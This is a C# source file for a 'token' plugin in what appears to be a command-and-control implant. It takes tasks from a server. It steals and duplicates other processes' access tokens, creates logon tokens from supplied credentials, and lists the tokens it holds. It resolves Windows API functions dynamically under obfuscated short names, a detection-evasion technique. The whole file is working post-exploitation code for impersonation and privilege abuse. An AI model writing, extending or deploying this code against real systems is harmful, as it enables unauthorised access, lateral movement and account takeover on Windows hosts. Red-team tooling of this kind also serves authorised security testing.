using Agent.Interfaces;
using Agent.Models;
using Agent.Utilities;
using Microsoft.Win32.SafeHandles;
using System.Runtime.InteropServices;
using System.Text.Json;
using System.Diagnostics;
using System.Security.Principal;
using Invoker.Dynamic;

namespace Agent
{
    public class Plugin : IPlugin
    {
        public string Name => "token";
        private IMessageManager messageManager { get; set; }
        private ITokenManager tokenManager { get; set; }
        private delegate bool logonUsrDelegate(string lpszUserName, string lpszDomain, string lpszPassword, Native.LogonType dwLogonType, Native.LogonProvider dwLogonProvider, out SafeAccessTokenHandle phToken, out object obj, out object obj2, out object obj3, out object obj4);
        private delegate bool openProcTokenDelegate(IntPtr ProcessHandle, uint desiredAccess, out SafeAccessTokenHandle TokenHandle);
        private delegate bool dupeTokenDelegate(IntPtr hExistingToken, uint dwDesiredAccess, IntPtr lpTokenAttributes, uint ImpersonationLevel, Native.TOKEN_TYPE TokenType, out SafeAccessTokenHandle phNewToken);
        private delegate bool closeHandleDelegate(IntPtr hObject);
        public Plugin(IMessageManager messageManager, IAgentConfig config, ILogger logger, ITokenManager tokenManager, ISpawner spawner, IPythonManager pythonManager)
        {
            this.messageManager = messageManager;
            this.tokenManager = tokenManager;
        }

        public async Task Execute(ServerJob job)
        {
            Dictionary<string, string> args = Misc.ConvertJsonStringToDict(job.task.parameters);
            List<string> funcs = new List<string>()
            {
                "lgu",
                "opt",
                "dte",
            };

            if(!Resolver.TryResolveFuncs(funcs, "aa32", out var err))
            {
                messageManager.WriteLine(err, job.task.id, true, "error");
                return;
            }

            if (!args.TryGetValue("action", out var action) || string.IsNullOrWhiteSpace(action))
            {
                messageManager.AddTaskResponse(new TaskResponse()
                {
                    user_output = "Failed: No action specified.",
                    status = "error",
                    completed = true,
                    task_id = job.task.id,
                }.ToJson());
                return;
            }

            switch (action.ToLower())
            {
                case "steal":
                    StealToken(job, args);
                    break;
                case "make":
                    MakeToken(job);
                    break;
                case "list":
                    messageManager.AddTaskResponse(tokenManager.List(job));
                    break;
                default:
                    messageManager.AddTaskResponse(new TaskResponse()
                    {
                        user_output = "Failed: Invalid action specified.",
                        status = "error",
                        completed = true,
                        task_id = job.task.id,
                    }.ToJson());
                    break;
            }
        }
        [System.Runtime.Versioning.SupportedOSPlatform("windows")]
        private void MakeToken(ServerJob job)
        {
            CreateToken? tokenOptions;
            try
            {
                tokenOptions = JsonSerializer.Deserialize(job.task.parameters, CreateTokenJsonContext.Default.CreateToken);
            }
            catch (Exception e)
            {
                messageManager.AddTaskResponse(new TaskResponse()
                {
                    user_output = $"Failed to parse token options: {e.Message}",
                    status = "error",
                    completed = true,
                    task_id = job.task.id,
                }.ToJson());
                return;
            }

            if (tokenOptions is null)
            {
                messageManager.AddTaskResponse(new TaskResponse()
                {
                    user_output = "Failed: Invalid token options.",
                    status = "error",
                    completed = true,
                    task_id = job.task.id,
                }.ToJson());
                return;
            }

            SafeAccessTokenHandle? hToken = null;
            bool ownershipTransferred = false;
            try
            {
                if (!Native.LogonUser(
                    tokenOptions.username,
                    tokenOptions.domain,
                    tokenOptions.password,
                    tokenOptions.netOnly ? Native.LogonType.LOGON32_LOGON_NEW_CREDENTIALS : Native.LogonType.LOGON32_LOGON_INTERACTIVE,
                    Native.LogonProvider.LOGON32_PROVIDER_DEFAULT,
                    out hToken
                    ))
                {
                    messageManager.AddTaskResponse(new TaskResponse()
                    {
                        user_output = $"Failed: {Marshal.GetLastWin32Error()}",
                        status = "error",
                        completed = true,
                        task_id = job.task.id,
                    }.ToJson());
                    return;
                }

                var response = this.tokenManager.AddToken(hToken, tokenOptions, job.task.id);
                ownershipTransferred = true;
                messageManager.AddTaskResponse(response.ToJson());
                return;
            }
            catch (Exception e)
            {
                messageManager.AddTaskResponse(new TaskResponse()
                {
                    user_output = $"Failed: {e}",
                    status = "error",
                    completed = true,
                    task_id = job.task.id,
                }.ToJson());
            }
            finally
            {
                if (!ownershipTransferred)
                {
                    hToken?.Dispose();
                }
            }
        }
        [System.Runtime.Versioning.SupportedOSPlatform("windows")]
        private void StealToken(ServerJob job, Dictionary<string, string> args)
        {
            if (!args.TryGetValue("pid", out var pidStr) || string.IsNullOrWhiteSpace(pidStr))
            {
                messageManager.AddTaskResponse(new TaskResponse()
                {
                    user_output = "Failed: no pid specified.",
                    status = "error",
                    completed = true,
                    task_id = job.task.id,
                }.ToJson());
                return;
            }

            if (!int.TryParse(pidStr, out var pid))
            {
                messageManager.AddTaskResponse(new TaskResponse()
                {
                    user_output = $"Failed: invalid pid '{pidStr}'.",
                    status = "error",
                    completed = true,
                    task_id = job.task.id,
                }.ToJson());
                return;
            }

            SafeAccessTokenHandle? hToken = null;
            SafeAccessTokenHandle? dupHandle = null;
            bool dupOwnershipTransferred = false;
            try
            {
                using var proc = Process.GetProcessById(pid);
                hToken = new SafeAccessTokenHandle();
                dupHandle = new SafeAccessTokenHandle();

                object[] optParams = new object[] { proc.Handle, (uint)TokenAccessLevels.MaximumAllowed, hToken };

                bool result = Generic.InvokeFunc<bool>(Resolver.GetFunc("opt"), typeof(openProcTokenDelegate), ref optParams);
                hToken = (SafeAccessTokenHandle)optParams[2];

                if (!result || hToken.IsInvalid)
                {
                    messageManager.AddTaskResponse(new TaskResponse()
                    {
                        user_output = $"Failed: {Marshal.GetLastWin32Error()}",
                        status = "error",
                        completed = true,
                        task_id = job.task.id,
                    }.ToJson());
                    return;
                }

                object[] dtParams = new object[] { hToken.DangerousGetHandle(), (uint)TokenAccessLevels.MaximumAllowed, IntPtr.Zero, (uint)TokenImpersonationLevel.Impersonation, Native.TOKEN_TYPE.TokenImpersonation, dupHandle };

                result = Generic.InvokeFunc<bool>(Resolver.GetFunc("dte"), typeof(dupeTokenDelegate), ref dtParams);
                dupHandle = (SafeAccessTokenHandle)dtParams[5];

                if (!result || dupHandle.IsInvalid)
                {
                    messageManager.AddTaskResponse(new TaskResponse()
                    {
                        user_output = $"Failed: {Marshal.GetLastWin32Error()}",
                        status = "error",
                        completed = true,
                        task_id = job.task.id,
                    }.ToJson());
                    return;
                }

                CreateToken tokenOptions = new CreateToken();
                tokenOptions.name = $"Process {proc.Id} (Duplicated)";
                tokenOptions.username = proc.Id.ToString();
                tokenOptions.domain = "stolen";
                var response = this.tokenManager.AddToken(dupHandle, tokenOptions, job.task.id);
                dupOwnershipTransferred = true;

                var addedToken = response.tokens?.FirstOrDefault();
                if (addedToken is not null)
                {
                    addedToken.process_id = proc.Id;
                }

                messageManager.AddTaskResponse(response.ToJson());
            }
            catch (Exception e)
            {
                messageManager.AddTaskResponse(new TaskResponse()
                {
                    user_output = $"Failed: {e}",
                    status = "error",
                    completed = true,
                    task_id = job.task.id,
                }.ToJson());
            }
            finally
            {
                hToken?.Dispose();
                if (!dupOwnershipTransferred)
                {
                    dupHandle?.Dispose();
                }
            }
        }
    }
}